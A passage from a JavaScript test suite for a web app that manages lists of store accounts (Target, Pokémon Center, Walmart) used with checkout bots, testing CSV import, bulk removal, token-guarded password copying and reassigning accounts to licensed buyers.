    const csvLines = ['email,password', '"quoted.one@example.com","p:ss"', 'quoted.two@example.com,"p,ss"', 'quoted.three@example.com,"a""b"',
      'trailing@example.com,pw-t,,', '"bad"@example.com:pw', 'stray@example.com,my"pass', 'tabbed@example.com\t"p""w"'].join("\r\n");
    const qd = await page2(await send(lsLink, { action: "add", accounts: csvLines, password: "" }));
    assert.ok(qd.includes("<p>Added 5 to your list.</p>") && qd.includes(`<p class="err">Lines 6, 7 couldn't be read: write each account as email:password.</p>`), qd.slice(0, 900));
    assert.deepEqual(dbRows("SELECT email, password FROM accounts WHERE store = '*' AND (email_norm LIKE 'quoted.%' OR email_norm IN ('trailing@example.com', 'tabbed@example.com')) ORDER BY email_norm"), [
      { email: "quoted.one@example.com", password: "p:ss" }, { email: "quoted.three@example.com", password: 'a"b' },
      { email: "quoted.two@example.com", password: "p,ss" }, { email: "tabbed@example.com", password: 'p"w' }, { email: "trailing@example.com", password: "pw-t" }]);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'stray@example.com'")[0].n, 0, "a stray quote is reported, not read as another password");
    assert.equal(dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE email LIKE '%"%'`)[0].n, 0, "no email with quotes in it");
    const nowhere = await page2(await send(lsLink, { action: "add", store: "nowhere", accounts: "added.five@example.com:pw" }));
    assert.ok(nowhere.includes(`<p class="err">Pick a store to add them to.</p>`));
    const empty = await page2(await send(lsLink, { action: "add", accounts: "  \n" }));
    assert.ok(empty.includes(`<p class="err">Paste the accounts to add, one per line.</p>`));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM accounts WHERE email_norm = 'added.five@example.com'")[0].n, 0);
  });
  await test("with a store's own list on the page too, Add asks which list they go on", async () => {
    sqlRun(`INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ('walmart', 'Own.One@example.com', 'own.one@example.com', 'own-pw', 1, 'x')`);
    try {
      const p = await page2(await view(lsLink, {}));
      assert.ok(p.includes(`<label>Add to<select name="store"><option value="*" selected>Your list (Target and Pokémon Center)</option><option value="walmart">Walmart's own list</option></select></label>`), p.slice(-2500));
      assert.ok(p.includes('aria-label="Tick every Walmart account"> Walmart <span class="count">1 free of 1</span>'), "its own section");
      const ad = await sendRaw(lsLink, { action: "add", store: "walmart", accounts: "own.two@example.com:pw2" });
      assert.match(ad.location, /&store=walmart$/, "it stays picked");
      const html = await page2(await view(lsLink, Object.fromEntries(new URLSearchParams(ad.location.split("?")[1]).entries())));
      assert.ok(html.includes("<p>Added 1 to your Walmart list.</p>") && html.includes('<option value="walmart" selected>'), html.slice(0, 900));
      assert.deepEqual(dbRows("SELECT store FROM accounts WHERE email_norm = 'own.two@example.com'"), [{ store: "walmart" }]);
    } finally {
      sqlRun("DELETE FROM accounts WHERE store = 'walmart'");
    }
  });
  await test("ticked accounts are removed together: it asks first, naming each once, then takes them off the list", async () => {
    const g = await bothStores("Hana W");
    const page0 = await page2(await view(lsLink, {}));
    const rows = listRows(), mine = rows.filter((a) => a.offer_id !== "reuse:*");
    for (const a of mine) assert.ok(page0.includes(`name="pick" form="bulk" value="${a.store} ${a.email_norm}"`), "a tick box for each: " + a.email);
    assert.ok(!rows.filter((a) => a.offer_id === "reuse:*").some((u) => page0.includes(`value="${u.store} ${u.email_norm}"`)), "none for a slot's row");
    assert.ok(page0.includes('<form id="bulk" method="post" class="bulk"') && page0.includes('value="ask-many">Remove</button>') && page0.includes("data-copy=\"logins\""), "the bar");
    for (const a of rows) assert.ok(!page0.includes(a.password), "never a password");
    const count = (es) => dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE email_norm IN (${es.map((e) => `'${e}'`).join(", ")})`)[0].n;
    const free = mine.filter((a) => !a.key_hash).slice(0, 2);
    assert.equal(free.length, 2);
    const picked = [g, ...free].map((a) => `* ${a.email_norm}`).concat(["* nobody.here@example.com"]), emails = [g, ...free].map((a) => a.email_norm);
    const noneRaw = await sendRaw(lsLink, { action: "ask-many" });
    assert.equal(noneRaw.status, 303, "nothing ticked goes back to the list by its link");
    const none = await page2(await send(lsLink, { action: "ask-many" }));
    assert.ok(none.includes(`<p class="err">Tick the accounts to remove first.</p>`), "nothing ticked");
    const askBody = new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "ask-many" }); picked.forEach((x) => askBody.append("pick", x));
    const ask = unescape(await (await fetchOnce(lsLink.split("?")[0], { method: "POST", body: askBody })).text());
    assert.ok(ask.includes("<h2>Remove accounts</h2>") && ask.includes('<p class="who">3 accounts</p>') && ask.includes("1 of the ones ticked isn't on your list any more.")
      && ask.includes('value="remove">Remove 3 from my list</button>') && ask.includes(">Keep them</button>"), ask.slice(0, 1500));
    for (const a of [g, ...free]) assert.ok(ask.includes(`<input type="hidden" name="email" value="${a.email_norm}">`) && ask.includes(`${a.email} · Target and Pokémon Center: `), "names " + a.email);
    assert.ok(ask.includes(`${free[0].email} · Target and Pokémon Center: Free`) && ask.includes(`${g.email} · Target and Pokémon Center: Given to license …${g.key_last4}, Hana W: Target, sent `), "and says where each one is", ask.slice(0, 1500));
    assert.equal(count(emails), 5, "asking removes nothing: the three, and Hana W's two slots' rows");
    await view(lsLink, { action: "remove", email: free[0].email_norm });
    assert.equal(count([free[0].email_norm]), 1, "a link (GET) removes nothing");
    const rmBody = new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "remove" }); emails.forEach((e) => rmBody.append("email", e)); rmBody.append("email", "nobody.here@example.com");
    const rm = await fetchOnce(lsLink.split("?")[0], { method: "POST", redirect: "manual", body: rmBody }); await rm.text();
    assert.equal(rm.status, 303);
    const done = unescape(await (await fetchOnce(new URL(rm.headers.get("location"), lsLink))).text());
    assert.ok(done.includes("<p>Took 3 accounts off your list. 1 wasn't on it any more.</p>"), done.slice(0, 600));
    assert.equal(count(emails), 0, "off the list, with Hana W's slots' rows");
    const empty = await page2(await send(lsLink, { action: "remove" }));
    assert.ok(empty.includes(`<p class="err">Tick the accounts to remove first.</p>`), "Remove with nothing ticked says so");
    const twice = await fetchOnce(lsLink.split("?")[0], { method: "POST", body: rmBody });
    assert.ok(unescape(await twice.text()).includes("<p>Those 4 weren't on your list any more.</p>"), "removing them again changes nothing");
  });
  await test("Copy email:password answers only a POST with the link's token, in the order ticked, and never goes in the page", async () => {
    const rows = dbRows("SELECT store, email, email_norm, password FROM accounts WHERE COALESCE(offer_id, '') NOT LIKE 'reuse:%' ORDER BY store, email_norm").slice(0, 3);
    assert.equal(rows.length, 3);
    const body = new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "copy" });
    [rows[2], rows[0], rows[1]].forEach((a) => body.append("pick", `${a.store} ${a.email_norm}`)); body.append("pick", "* nobody.here@example.com"); body.append("pick", `${rows[0].store} ${rows[0].email_norm}`);
    const r = await fetchOnce(lsLink.split("?")[0], { method: "POST", body }), d = await r.json();
    assert.equal(r.status, 200); assert.equal(r.headers.get("cache-control"), "no-store"); assert.equal(r.headers.get("access-control-allow-origin"), null, "no other site can read it");
    assert.deepEqual(d, { lines: [rows[2], rows[0], rows[1]].map((a) => `${a.email}:${a.password}`), missing: 1, over: 0 }, "in the order ticked, once each");
    const wrong = new URLSearchParams(body); wrong.set("t", "wrong-token");
    const w = await fetchOnce(lsLink.split("?")[0], { method: "POST", body: wrong }), wt = await w.text();
    assert.equal(w.status, 404); assert.ok(!wt.includes(rows[0].password), "never without the token");
    const g = await page2(await view(lsLink, { action: "copy", pick: `${rows[0].store} ${rows[0].email_norm}` }));
    assert.ok(g.includes("<h2>Your list for Use Assigned Account</h2>") && !g.includes(rows[0].password), "a link (GET) shows the list, never a password");
  });
  await test("ticks work on a typed store whose name has a | or spaces, and past 5000 ticked the page says how many it left out", async () => {
    sqlRun(`INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id) VALUES ('other:a|b c', 'Typed.One@example.com', 'typed.one@example.com', 'typed-pw', 1, 'x')`);
    const page1 = await page2(await view(lsLink, {}));
    assert.ok(page1.includes('value="other:a|b c typed.one@example.com"'), "its tick");
    const one = new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "copy" }); one.append("pick", "other:a|b c typed.one@example.com");
    assert.deepEqual(await (await fetchOnce(lsLink.split("?")[0], { method: "POST", body: one })).json(), { lines: ["Typed.One@example.com:typed-pw"], missing: 0, over: 0 });
    // 5003 ticked: Copy takes 5000 and says how many more; Remove's question says so too.
    sqlRun(`WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n WHERE i < 5002)
      INSERT INTO accounts (store, email, email_norm, password, added_at, offer_id) SELECT 'bulktest', 'bulk' || i || '@example.com', 'bulk' || i || '@example.com', 'pw' || i, 1, 'x' FROM n`);
    try {
      const many = new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "copy" });
      for (let i = 1; i <= 5002; i++) many.append("pick", `bulktest bulk${i}@example.com`);
      many.append("pick", "other:a|b c typed.one@example.com");
      const d = await (await fetchOnce(lsLink.split("?")[0], { method: "POST", body: many })).json();
      assert.equal(d.lines.length, 5000); assert.equal(d.over, 3); assert.equal(d.missing, 0); assert.equal(d.lines[0], "bulk1@example.com:pw1");
      many.set("action", "ask-many");
      const ask = unescape(await (await fetchOnce(lsLink.split("?")[0], { method: "POST", body: many })).text());
      assert.ok(ask.includes('<p class="who">5000 accounts</p>') && ask.includes("3 more ticked aren't included: 5000 at most at once. Remove them next."), ask.slice(0, 400));
    } finally {
      sqlRun("DELETE FROM accounts WHERE store IN ('bulktest', 'other:a|b c')");
    }
    const gone = new URLSearchParams({ t: new URL(lsLink).searchParams.get("t"), action: "copy" }); gone.append("pick", "other:a|b c typed.one@example.com");
    assert.deepEqual(await (await fetchOnce(lsLink.split("?")[0], { method: "POST", body: gone })).json(), { lines: [], missing: 1, over: 0 }, "none left: nothing to copy");
  });
  // Reassign (2026-10-14, the owner's request): a buyer's account swapped for another, when something's wrong with it. Rosa is
  // the buyer here.
  let rosaKey, rosaOld, rosaNew;
  const rosaPair = async (name, batch = "ra" + rid()) => {
    const before = webhookPosts.length;
    const r = await fetchOnce(BASE + "/submissions", { method: "POST", headers: { authorization: "Bearer " + rosaKey, "content-type": "application/json" },
      body: JSON.stringify({ files: [tgFile([name]), pcFile([name])], name: "Rosa", slots: 2, batch, stores: [{ name: "Target", n: 1, seller: 1 }, { name: "Pokémon Center", n: 1, seller: 1 }] }) });
    assert.equal(r.status, 200, await r.clone().text()); await r.text();
    const m = batchPost(before); assert.ok(m, "posted");
    const a = listRows().find((x) => x.store === "*" && x.profile === name && x.key_hash); assert.ok(a, name + " has one");
    return { a, m };
  };
  const masterOf = (e) => dbRows(`SELECT email, email_norm, password, key_hash, key_last4, profile, batch, store_name, sent_at, assigned_at FROM accounts WHERE store = '*' AND email_norm = '${e}'`)[0];
  const masterFor = (profile) => dbRows(`SELECT email, email_norm, password, key_hash, key_last4, profile, batch, store_name, sent_at, assigned_at FROM accounts WHERE store = '*' AND profile = '${profile}' AND key_hash IS NOT NULL`);
  const slotRowsOf2 = (e) => dbRows(`SELECT store, email, email_norm, password, key_hash, profile, batch, sent_at, assigned_at FROM accounts WHERE offer_id = 'reuse:*' AND email_norm = '${e}' ORDER BY store DESC`);
  const rowsWith = (e) => dbRows(`SELECT COUNT(*) AS n FROM accounts WHERE email_norm = '${e}'`)[0].n;
  const freeOnList = () => dbRows("SELECT COUNT(*) AS n FROM accounts m WHERE store = '*' AND key_hash IS NULL AND NOT EXISTS (SELECT 1 FROM accounts x WHERE x.email_norm = m.email_norm AND x.store <> '*')")[0].n;
  // A POST with a field given more than once (ticks, emails).
  const postPairs = (link, pairs, redirect = "follow") => fetchOnce(link.split("?")[0], { method: "POST", redirect, body: new URLSearchParams([["t", new URL(link).searchParams.get("t")], ...pairs]) });
  const after = async (location) => { const r = await fetchOnce(new URL(location, lsLink)); return unescape(await r.text()); };
  const reassignTo = async (a, body) => { const r = await sendRaw(lsLink, { action: "do-reassign", email: a.email_norm, ...body }); assert.equal(r.status, 303, "back to the list"); return r; };
  await test("setup: Rosa, a buyer, and free accounts on the list", async () => {
    rosaKey = await newKey("rosa");
    const add = await page2(await send(lsLink, { action: "add", accounts: Array.from({ length: 16 }, (_, i) => `re${i + 1}@example.com:Re-Pw-${i + 1}`).join("\n") }));
    assert.ok(add.includes("<p>Added 16 to your list.</p>"), add.slice(0, 600));
  });
  await test("Reassign gives a buyer's slots a free account from the list in place of theirs, and takes the old one off", async () => {
    const { a } = await rosaPair("Rosa A");
    const a0 = masterOf(a.email_norm);
    rosaOld = a.email;
    const uses0 = slotRowsOf2(a.email_norm);
    assert.deepEqual(uses0.map((u) => u.store), ["target", "pokemoncenter"], "its Target and Pokémon Center slots' rows");
    // Its button on the list, and on its Edit page; a free account has none.
    const list0 = await page2(await view(lsLink, {}));
    const btn = (e) => `name="email" value="${e}"><button class="ed" type="submit" name="action" value="reassign">Reassign</button>`;
    assert.ok(list0.includes(btn(a.email_norm)), "a given account has Reassign");
    const free = listRows().find((x) => x.store === "*" && !x.key_hash);
    assert.ok(!list0.includes(btn(free.email_norm)), "a free one doesn't");
    assert.ok(list0.includes('<button type="submit" class="ed" name="action" value="reassign">Reassign</button>'), "the bar has it too");
    assert.ok(list0.includes("or reassigned: Reassign gives their slots another account in its place, if something's wrong with it."), "the page says what it does");
    const edit = await page2(await view(lsLink, { action: "edit", store: "*", email: a.email_norm }));
    assert.ok(edit.includes("<h3>Reassign it</h3>") && edit.includes("Their slots can get another account in its place, from your list or one you add.") && edit.includes('value="reassign">Reassign…</button>'), edit.slice(0, 1500));
    // The question changes nothing by itself.
    const free0 = freeOnList(), posts0 = webhookPosts.length;
    const ask = await page2(await view(lsLink, { action: "reassign", email: a.email_norm }));
    assert.ok(ask.includes("<h2>Reassign an account</h2>") && ask.includes(`<p class="who">${a.email}</p>`), ask.slice(0, 800));
    assert.ok(ask.includes(`Given to license …${a.key_last4}, Rosa A: Target, sent ${at(uses0[0].sent_at)}; Pokémon Center, sent ${at(uses0[1].sent_at)}`), "whose it is and its slots");
    assert.ok(ask.includes(`<input type="radio" name="how" value="list" checked><span>A free account from my list, picked at random <span class="hint">(${free0} free)</span>`), "a free one from the list, to start");
    assert.ok(ask.includes('<input type="radio" name="old" value="remove" required><span>Take it off my list for good</span>') && ask.includes('<input type="radio" name="old" value="free" required><span>Put it back on my list as free</span>')
      && !/name="old" value="\w+" required checked/.test(ask), "what happens to the old one, with nothing picked to start");
    assert.ok(ask.includes("change the email in their profile in your bot (and the login, for Target). Order alerts follow the account: the buyer gets them for the new one, and no more for the old one."));
    for (const x of listRows().filter((y) => y.password)) assert.ok(!ask.includes(x.password), "never a password");
    await view(lsLink, { action: "do-reassign", email: a.email_norm, how: "list", old: "remove" });
    assert.deepEqual(masterOf(a.email_norm), a0, "a link (GET) changes nothing");
    // Reassigned.
    const r = await reassignTo(a, { how: "list", old: "remove" });
    const [n] = masterFor("Rosa A");
    rosaNew = n.email;
    assert.notEqual(n.email_norm, a.email_norm);
    assert.deepEqual(new URLSearchParams(r.location.split("?")[1]).getAll("tick"), ["* " + n.email_norm], "the new one comes ticked");
    assert.deepEqual({ key_hash: n.key_hash, key_last4: n.key_last4, batch: n.batch, store_name: n.store_name, sent_at: n.sent_at },
      { key_hash: a0.key_hash, key_last4: a0.key_last4, batch: a0.batch, store_name: a0.store_name, sent_at: a0.sent_at }, "it takes over what the old one had");
    assert.ok(n.assigned_at >= uses0[0].sent_at, "given out now (order alerts drop older orders)");
    const uses1 = slotRowsOf2(n.email_norm);
    assert.deepEqual(uses1.map((u) => [u.store, u.email, u.password, u.batch, u.sent_at, u.assigned_at]),
      uses0.map((u) => [u.store, n.email, n.password, u.batch, u.sent_at, n.assigned_at]), "its slots' rows take the new email and password, in the same batches");
    assert.equal(rowsWith(a.email_norm), 0, "the old one is off the list, and no slot's row has it");
    assert.equal(freeOnList(), free0 - 1);
    // The channel hears it, without a password.
    assert.equal(webhookPosts.length, posts0 + 1);
    const note = webhookPosts.at(-1).content;
    assert.equal(note, `🔁 **Reassigned 1 account** on your list for Use Assigned Account\nlicense …${a.key_last4}, Rosa A: ${a.email} → ${n.email}\n-# The old one came off your list. Batches already posted have the old email: change it in your bot.`);
    assert.ok(!note.includes(n.password) && !note.includes(a.password));
    // Back on the list, saying so, with the new one ticked for Copy email:password.
    const page1 = await after(r.location);
    assert.ok(page1.includes(`<p>Reassigned license …${a.key_last4}, Rosa A: their Target and Pokémon Center slots now use ${n.email} in place of ${a.email}, which came off your list. Change the email in their profile in your bot (and Target's login): the new account is ticked below, so Copy email:password copies it.</p>`), page1.slice(0, 1200));
    assert.ok(page1.includes(`value="* ${n.email_norm}" data-store="*" data-email="${n.email}" aria-label="Tick ${n.email}" checked>`), "ticked");
    assert.equal((page1.match(/ checked>/g) || []).length, 1, "only that one");
    assert.ok(page1.includes(`Given to license …${a.key_last4}, Rosa A:<br>Target, sent ${at(uses0[0].sent_at)}<br>Pokémon Center, sent ${at(uses0[1].sent_at)}</td>`), "its slots, as they were sent");
    const copied = await (await postPairs(lsLink, [["action", "copy"], ["pick", "* " + n.email_norm]])).json();
    assert.deepEqual(copied.lines, [`${n.email}:${n.password}`]);
    // The same profile sent again gets the new one: its logins file has it.
    const again = await rosaPair("Rosa A");
    assert.equal(again.a.email_norm, n.email_norm, "the same account for the profile");
    const logins = plain(again.m).find((f) => f.name.endsWith("-target-logins.txt"));
    assert.ok(logins && logins.text.includes(`${n.email}:${n.password}`), "Target's logins file has the new account");
    assert.ok(!JSON.stringify(again.m.files).includes(a.email), "never the old one");
    // Reassigning it again (the old one, now gone) says so.
    const gone = await page2(await view(lsLink, { action: "reassign", email: a.email_norm }));
    assert.ok(gone.includes(`<p class="err">${a.email_norm} isn't on your list any more.</p>`), gone.slice(0, 600));
  });
  await test("Reassign to a typed account: a free one on the list by its email, or a new one as email:password; the old one can go back free", async () => {
    const { a } = await rosaPair("Rosa B");
    const try1 = async (body) => {
      const html = await page2(await send(lsLink, { action: "do-reassign", email: a.email_norm, old: "remove", ...body }));
      assert.equal(masterOf(a.email_norm).key_hash, a.key_hash, "nothing changed: " + JSON.stringify(body));
      return (html.match(/<p class="err">([^<]*)<\/p>/) || [])[1];
    };
    assert.equal(await try1({ how: "these", accounts: "" }), "Type one account: the one to give them.");
    assert.equal(await try1({ how: "these", accounts: "re5@example.com\nre6@example.com" }), "Type one account: the one to give them, not 2.");
    assert.equal(await try1({ how: "list", accounts: "re5@example.com" }), 'You typed an account, but picked a free account from your list: pick "This account" to use what you typed, or empty the box.');
    assert.equal(await try1({ how: "", accounts: "" }), "Pick which account they get.");
    assert.equal(await try1({ how: "these", accounts: "not an email" }), "Line 1 couldn't be read: write the email of a free account on your list, or email:password for a new one.");
    assert.equal(await try1({ how: "these", accounts: a.email }), `${a.email} is one of the accounts you're reassigning: type another.`);
    assert.equal(await try1({ how: "these", accounts: rosaNew }), `${rosaNew} is given to license …${a.key_last4}, Rosa A: type a free one.`);
    assert.equal(await try1({ how: "these", accounts: "nobody.here@example.com" }), "nobody.here@example.com isn't on your list: write it as email:password to put it on.");
    sqlRun("INSERT INTO accounts (store, email, email_norm, password, added_at) VALUES ('walmart', 'wm1@example.com', 'wm1@example.com', 'Wm-Pw', 1)");
    try { assert.equal(await try1({ how: "these", accounts: "wm1@example.com:Wm-Pw" }), "wm1@example.com is on your Walmart list too: type another."); }
    finally { sqlRun("DELETE FROM accounts WHERE email_norm = 'wm1@example.com'"); }
    assert.equal(rowsWith("nobody.here@example.com"), 0);
    // What was typed stays in the box when it's asked again.
    const kept = await page2(await send(lsLink, { action: "do-reassign", email: a.email_norm, how: "these", old: "free", accounts: "nobody.here@example.com" }));
    assert.ok(kept.includes('name="accounts" value="nobody.here@example.com"') && kept.includes('<input type="radio" name="how" value="these" checked>') && kept.includes('<input type="radio" name="old" value="free" required checked>'), kept.slice(0, 2000));
    // A new one, as email:password: it goes on the list and to them; the old one goes back free, with its password.
    const r = await reassignTo(a, { how: "these", accounts: "Brand.New@example.com:Brand-Pw-1", old: "free" });
    const n = masterOf("brand.new@example.com");
    assert.deepEqual([n.email, n.password, n.key_hash, n.profile], ["Brand.New@example.com", "Brand-Pw-1", a.key_hash, "Rosa B"]);
    assert.deepEqual(slotRowsOf2("brand.new@example.com").map((u) => [u.store, u.email, u.password]), [["target", "Brand.New@example.com", "Brand-Pw-1"], ["pokemoncenter", "Brand.New@example.com", "Brand-Pw-1"]]);
    const old = masterOf(a.email_norm);
    assert.deepEqual([old.key_hash, old.profile, old.batch, old.password], [null, null, null, a.password], "the old one is free on the list, with its password");
    assert.deepEqual(slotRowsOf2(a.email_norm), []);
    const page1 = await after(r.location);
    assert.ok(page1.includes(`in place of ${a.email}, which is free on your list again.`), page1.slice(0, 1000));
    assert.ok(webhookPosts.at(-1).content.endsWith("-# The old one is free on your list again. Batches already posted have the old email: change it in your bot."));
    // A free one on the list, by its email alone (put on the list after Rosa C's slots took theirs, so they can't have taken it).
    const c = (await rosaPair("Rosa C")).a;
    await send(lsLink, { action: "add", accounts: "typed1@example.com:Typed-Pw-1" });
    await reassignTo(c, { how: "these", accounts: "TYPED1@example.com", old: "remove" });
    const t1 = masterOf("typed1@example.com");
    assert.deepEqual([t1.key_hash, t1.profile, t1.password], [c.key_hash, "Rosa C", "Typed-Pw-1"]);
    assert.equal(rowsWith(c.email_norm), 0);
    // One on the list already, typed with another password: it keeps its own, and the page says so.
    const d = (await rosaPair("Rosa D")).a;
    await send(lsLink, { action: "add", accounts: "typed2@example.com:Typed-Pw-2" });
    const rd = await reassignTo(d, { how: "these", accounts: "typed2@example.com:Other-Pw", old: "remove" });
    assert.deepEqual(slotRowsOf2("typed2@example.com").map((u) => u.password), ["Typed-Pw-2", "Typed-Pw-2"]);
    assert.ok((await after(rd.location)).includes("typed2@example.com was on your list already, and kept the password it had (Edit changes it)."));
  });
  await test("ticked accounts are reassigned together; the ones it can't do are named, and the new ones come ticked", async () => {
    const e = (await rosaPair("Rosa E")).a, f = (await rosaPair("Rosa F")).a;
    const free = listRows().find((x) => x.store === "*" && !x.key_hash);
    const ask = await page2(await postPairs(lsLink, [["action", "reassign"], ["pick", "* " + e.email_norm], ["pick", "* " + f.email_norm], ["pick", "* " + free.email_norm], ["pick", "kohls nobody@example.com"]]));
    assert.ok(ask.includes("<h2>Reassign 2 accounts</h2>") && ask.includes('<p class="who">2 accounts</p>'), ask.slice(0, 800));
    assert.ok(ask.includes(`${e.email} · Given to license …${e.key_last4}, Rosa E: Target, sent `) && ask.includes(`${f.email} · Given to license …${f.key_last4}, Rosa F: Target, sent `));
    assert.ok(ask.includes("<p class=\"small\">1 is free, not given to a buyer. 1 is on a store's own list: Reassign is for your list (Target and Pokémon Center).</p>"), ask.slice(0, 1500));
    assert.ok(ask.includes('<textarea name="accounts"') && ask.includes("These accounts, one for each, in the order above") && ask.includes('value="do-reassign">Reassign 2</button>'));
    const one = await page2(await postPairs(lsLink, [["action", "do-reassign"], ["email", e.email_norm], ["email", f.email_norm], ["how", "these"], ["old", "remove"], ["accounts", "re7@example.com"]]));
    assert.ok(one.includes('<p class="err">Type 2 accounts, one for each: you typed 1.</p>'));
    const twice = await page2(await postPairs(lsLink, [["action", "do-reassign"], ["email", e.email_norm], ["email", f.email_norm], ["how", "these"], ["old", "remove"], ["accounts", "re7@example.com\nRE7@example.com"]]));
    assert.ok(twice.includes('<p class="err">RE7@example.com is in the box twice: each one gets an account of its own.</p>'));
    const posts0 = webhookPosts.length;
    const r = await postPairs(lsLink, [["action", "do-reassign"], ["email", e.email_norm], ["email", f.email_norm], ["how", "list"], ["old", "remove"], ["accounts", ""]], "manual");
    assert.equal(r.status, 303); const loc = r.headers.get("location"); await r.text();
    const [ne] = masterFor("Rosa E"), [nf] = masterFor("Rosa F");
    assert.ok(ne.email_norm !== e.email_norm && nf.email_norm !== f.email_norm && ne.email_norm !== nf.email_norm);
    assert.equal(rowsWith(e.email_norm) + rowsWith(f.email_norm), 0);
    const page1 = await after(loc);
    assert.ok(page1.includes(`<p>Reassigned 2 accounts (Rosa E: ${e.email} → ${ne.email}; Rosa F: ${f.email} → ${nf.email}). The old ones came off your list. Change the emails in those profiles in your bot (and Target's logins): the new accounts are ticked below, so Copy email:password copies them.</p>`), page1.slice(0, 1200));
    assert.equal((page1.match(/ checked>/g) || []).length, 2);
    assert.equal(webhookPosts.length, posts0 + 1);
    assert.equal(webhookPosts.at(-1).content, `🔁 **Reassigned 2 accounts** on your list for Use Assigned Account\nlicense …${e.key_last4}, Rosa E: ${e.email} → ${ne.email}\nlicense …${f.key_last4}, Rosa F: ${f.email} → ${nf.email}\n-# The old ones came off your list. Batches already posted have the old email: change it in your bot.`);
    // Nothing ticked, or none that can be: back to the list, saying why.
    const none = await postPairs(lsLink, [["action", "reassign"]], "manual"); await none.text();
    assert.equal(none.status, 303); assert.match(none.headers.get("location"), /err=Tick\+the\+accounts\+to\+reassign\+first\./);
    const stillFree = listRows().find((x) => x.store === "*" && !x.key_hash);   // read again: the reassign may have given out the one above
    const onlyFree = await postPairs(lsLink, [["action", "reassign"], ["pick", "* " + stillFree.email_norm]], "manual"); await onlyFree.text();
    assert.equal(onlyFree.status, 303);
    assert.ok((await after(onlyFree.headers.get("location"))).includes(`<p class="err">${stillFree.email} is free, not given to a buyer.</p>`));
  });
  await test("Reassign waits while a batch of the buyer's is being sent, and says when the list has no free account left", async () => {
    const { a } = await rosaPair("Rosa G");
    const held = async (why) => {
      const ask = await page2(await view(lsLink, { action: "reassign", email: a.email_norm }));
      assert.ok(ask.includes(`<p class="err">${a.email} ${why}</p>`), ask.slice(0, 800));
      const r = await reassignTo(a, { how: "list", old: "remove" });
      assert.ok((await after(r.location)).includes(`<p class="err">${a.email} ${why}</p>`));
      assert.equal(masterOf(a.email_norm).key_hash, a.key_hash, "nothing changed");
    };
    // A batch of theirs not posted yet (its accounts were read before it posts).
    sqlRun(`INSERT INTO submissions (id, key_hash, key_last4, name, slots, bytes, key_id, created_at) VALUES ('sending1', '${a.key_hash}', '${a.key_last4}', '', 1, 1, 'CSV', ${Date.now()})`);
    try { await held("is in a batch being sent: try again in a minute."); }
    finally { sqlRun("DELETE FROM submissions WHERE id = 'sending1'"); }
    // One whose worker stopped long ago doesn't hold it.
    sqlRun(`INSERT INTO submissions (id, key_hash, key_last4, name, slots, bytes, key_id, created_at) VALUES ('sending2', '${a.key_hash}', '${a.key_last4}', '', 1, 1, 'CSV', ${Date.now() - 11 * 60000})`);
    try { assert.ok((await page2(await view(lsLink, { action: "reassign", email: a.email_norm }))).includes('value="do-reassign">Reassign</button>')); }
    finally { sqlRun("DELETE FROM submissions WHERE id = 'sending2'"); }
    // A slot's row in a batch being sent.
    sqlRun(`UPDATE accounts SET sent_at = NULL WHERE offer_id = 'reuse:*' AND store = 'pokemoncenter' AND email_norm = '${a.email_norm}'`);
    const ps = slotRowsOf2(a.email_norm);
    try { await held("is in a batch being sent: try again in a minute."); }
    finally { sqlRun(`UPDATE accounts SET sent_at = ${ps[0].sent_at} WHERE offer_id = 'reuse:*' AND store = 'pokemoncenter' AND email_norm = '${a.email_norm}'`); }
    // None free: the question starts on typing one, and a free one from the list says there's none.
    sqlRun("UPDATE accounts SET key_hash = 'held-for-test' WHERE store = '*' AND key_hash IS NULL");
    try {
      const ask = await page2(await view(lsLink, { action: "reassign", email: a.email_norm }));
      assert.ok(ask.includes('<input type="radio" name="how" value="list" disabled><span>A free account from my list, picked at random <span class="hint">(none free)</span>') && ask.includes('<input type="radio" name="how" value="these" checked>'), ask.slice(0, 1500));
      const r = await reassignTo(a, { how: "list", old: "remove" });
      assert.ok((await after(r.location)).includes(`<p class="err">${a.email} got no new account: your list has no free one left.</p>`));
      assert.equal(masterOf(a.email_norm).key_hash, a.key_hash);
    } finally { sqlRun("UPDATE accounts SET key_hash = NULL WHERE key_hash = 'held-for-test'"); }
  });
  await test("declining the batch after a reassign puts the new account back on the list; the old one stays off", async () => {
    const { a, m } = await rosaPair("Rosa H");
    await reassignTo(a, { how: "list", old: "remove" });
    const [n] = masterFor("Rosa H");
    const link = approveLink(m.content);
    assert.match(await (await approvePost(link, "decline-ask")).text(), /The 1 account given to them goes back on your list\./);
    assert.match(await (await approvePost(link, "decline")).text(), /1 account given to them is back on your list\./);
    const back = masterOf(n.email_norm);
    assert.deepEqual([back.key_hash, back.profile], [null, null], "the new one is free again");
    assert.deepEqual(slotRowsOf2(n.email_norm), []);
    assert.equal(rowsWith(a.email_norm), 0, "the old one stays off");
  });
  await test("reassigning several with the old ones put back free never gives one of them to another of its buyers", async () => {
    const i1 = (await rosaPair("Rosa I")).a, j1 = (await rosaPair("Rosa J")).a;
    const keep = listRows().find((x) => x.store === "*" && !x.key_hash);
    sqlRun(`UPDATE accounts SET key_hash = 'held-for-test' WHERE store = '*' AND key_hash IS NULL AND email_norm <> '${keep.email_norm}'`);
    try {
      const r = await postPairs(lsLink, [["action", "do-reassign"], ["email", i1.email_norm], ["email", j1.email_norm], ["how", "list"], ["old", "free"], ["accounts", ""]], "manual");
      assert.equal(r.status, 303); const loc = r.headers.get("location"); await r.text();
      const page1 = await after(loc);
      assert.ok(page1.includes(`their Target and Pokémon Center slots now use ${keep.email} in place of ${i1.email}, which is free on your list again.`), page1.slice(0, 1200));
      assert.ok(page1.includes(`<p class="err">${j1.email} got no new account: the only free ones left are the old ones this put back.</p>`), "not Rosa I's old one");
      assert.deepEqual([masterOf(i1.email_norm).key_hash, masterOf(j1.email_norm).key_hash, masterOf(j1.email_norm).profile], [null, j1.key_hash, "Rosa J"]);
      assert.deepEqual(slotRowsOf2(i1.email_norm), [], "no slot has Rosa I's old one");
